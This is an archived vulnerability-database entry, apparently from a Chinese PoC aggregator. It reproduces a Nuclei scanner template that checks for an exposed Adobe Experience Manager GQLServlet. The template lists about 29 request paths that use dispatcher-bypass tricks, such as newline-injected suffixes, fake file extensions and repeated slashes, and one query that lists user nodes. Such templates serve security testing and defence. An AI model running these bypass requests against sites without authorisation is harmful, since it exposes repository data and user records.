---
title: 'aem-gql-servlet: AEM GQLServlet'
cve: ''
severity: 低危
type: ''
vendor: adobe
product: AEM GQLServlet
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/aem/aem-gql-servlet.yaml
biupoc_url: https://poc.biu.life/ti/Up91LcGUkrwn5_beo9ARAf-cTObkoZYEuRmviB8X8wGv3L4nehSIi2wSpOWs0vCINb0
references:
- https://github.com/thomashartm/burp-aem-scanner/blob/master/src/main/java/burp/actions/dispatcher/GQLServletExposed.java
- https://speakerdeck.com/0ang3el/hunting-for-security-bugs-in-aem-webapps
- https://s4e.io/tools/aem-gqlservlet-scanner
- https://github.com/projectdiscovery/nuclei-templates/issues/11244
- https://github.com/Elsfa7-110/kenzer-templates
- https://developer.adobe.com/experience-manager/reference-materials/6-5/javadoc/index.html?org/apache/jackrabbit/commons/query/GQL.html
- https://medium.com/@bsaravanaprakash/aem-graphql-fa%C3%A7ade-patterns-building-wrappers-apis-around-aem-graphql-92f36f5a79d8
- https://experienceleaguecommunities.adobe.com/adobe-experience-manager-sites-8/how-to-enable-graphql-43122
- https://slcyber.io/research-center/finding-critical-bugs-in-adobe-experience-manager/
- https://adapt.to/2019/presentations/adaptto2019-securing-aem-webapps-by-hacking-them-mikhail-egorov.pdf
---

# aem-gql-servlet: AEM GQLServlet

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Up91LcGUkrwn5_beo9ARAf-cTObkoZYEuRmviB8X8wGv3L4nehSIi2wSpOWs0vCINb0) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：AEM GQLServlet
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

AEM GQLServlet is exposed.

## PoC

```yaml
id: aem-gql-servlet

info:
  name: AEM GQLServlet
  author: dhiyaneshDk,prettyboyaaditya
  severity: low
  description: AEM GQLServlet is exposed.
  reference:
    - https://helpx.adobe.com/experience-manager/6-3/sites/developing/using/reference-materials/javadoc/index.html?org/apache/jackrabbit/commons/query/GQL.html
  classification:
    cpe: cpe:2.3:a:adobe:experience_manager:*:*:*:*:*:*:*:*
  metadata:
    max-request: 29
    vendor: adobe
    product: experience_manager
    shodan-query: http.component:"Adobe Experience Manager"
  tags: aem,misconfig,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}{{paths}}"

    payloads:
      paths:
        - "/bin/wcm/search/gql.json?query=type:User%20limit:..1&pathPrefix=&p.ico"
        - "/bin/wcm/search/gql.servlet.json?query=type:base%20limit:..1&pathPrefix="
        - "/bin/wcm/search/gql.json?query=type:base%20limit:..1&pathPrefix="
        - "/bin/wcm/search/gql.json/a.1.json?query=type:base%20limit:..1&pathPrefix="
        - "/bin/wcm/search/gql.json/a.4.2.1...json?query=type:base%20limit:..1&pathPrefix="
        - "/bin/wcm/search/gql.json;%0aa.css?query=type:base%20limit:..1&pathPrefix="
        - "/bin/wcm/search/gql.json;%0aa.html?query=type:base%20limit:..1&pathPrefix="
        - "/bin/wcm/search/gql.json;%0aa.js?query=type:base%20limit:..1&pathPrefix="
        - "/bin/wcm/search/gql.json;%0aa.png?query=type:base%20limit:..1&pathPrefix="
        - "/bin/wcm/search/gql.json;%0aa.ico?query=type:base%20limit:..1&pathPrefix="
        - "/bin/wcm/search/gql.json/a.css?query=type:base%20limit:..1&pathPrefix="
        - "/bin/wcm/search/gql.json/a.js?query=type:base%20limit:..1&pathPrefix="
        - "/bin/wcm/search/gql.json/a.ico?query=type:base%20limit:..1&pathPrefix="
        - "/bin/wcm/search/gql.json/a.png?query=type:base%20limit:..1&pathPrefix="
        - "/bin/wcm/search/gql.json/a.html?query=type:base%20limit:..1&pathPrefix="
        - "///bin///wcm///search///gql.servlet.json?query=type:base%20limit:..1&pathPrefix="
        - "///bin///wcm///search///gql.json?query=type:base%20limit:..1&pathPrefix="
        - "///bin///wcm///search///gql.json///a.1.json?query=type:base%20limit:..1&pathPrefix="
        - "///bin///wcm///search///gql.json///a.4.2.1...json?query=type:base%20limit:..1&pathPrefix="
        - "///bin///wcm///search///gql.json;%0aa.css?query=type:base%20limit:..1&pathPrefix="
        - "///bin///wcm///search///gql.json;%0aa.js?query=type:base%20limit:..1&pathPrefix="
        - "///bin///wcm///search///gql.json;%0aa.html?query=type:base%20limit:..1&pathPrefix="
        - "///bin///wcm///search///gql.json;%0aa.png?query=type:base%20limit:..1&pathPrefix="
        - "///bin///wcm///search///gql.json;%0aa.ico?query=type:base%20limit:..1&pathPrefix="
        - "///bin///wcm///search///gql.json///a.css?query=type:base%20limit:..1&pathPrefix="
        - "///bin///wcm///search///gql.json///a.ico?query=type:base%20limit:..1&pathPrefix="
        - "///bin///wcm///search///gql.json///a.png?query=type:base%20limit:..1&pathPrefix="
        - "///bin///wcm///search///gql.json///a.js?query=type:base%20limit:..1&pathPrefix="
        - "///bin///wcm///search///gql.json///a.html?query=type:base%20limit:..1&pathPrefix="
    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200

      - type: word
        words:
          - 'excerpt'
          - 'path'
          - 'hits'
        condition: and
# digest: 4b0a00483046022100975a76259879928d65d7a4bf42bb76bc91ac1b5f5bcf56782733801b580b4556022100e2ed9d61c3a8a7def79fba7e2e0c56d4bd59eabd957f662602e9edb98fa84a3c:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_aem-gql-servlet-aem-gqlservlet.yaml`](../../pocs/2025/2025_aem-gql-servlet-aem-gqlservlet.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/aem/aem-gql-servlet.yaml
- https://github.com/thomashartm/burp-aem-scanner/blob/master/src/main/java/burp/actions/dispatcher/GQLServletExposed.java
- https://speakerdeck.com/0ang3el/hunting-for-security-bugs-in-aem-webapps
- https://s4e.io/tools/aem-gqlservlet-scanner
- https://github.com/projectdiscovery/nuclei-templates/issues/11244
- https://github.com/Elsfa7-110/kenzer-templates
- https://developer.adobe.com/experience-manager/reference-materials/6-5/javadoc/index.html?org/apache/jackrabbit/commons/query/GQL.html
- https://medium.com/@bsaravanaprakash/aem-graphql-fa%C3%A7ade-patterns-building-wrappers-apis-around-aem-graphql-92f36f5a79d8
- https://experienceleaguecommunities.adobe.com/adobe-experience-manager-sites-8/how-to-enable-graphql-43122
- https://slcyber.io/research-center/finding-critical-bugs-in-adobe-experience-manager/
- https://adapt.to/2019/presentations/adaptto2019-securing-aem-webapps-by-hacking-them-mikhail-egorov.pdf
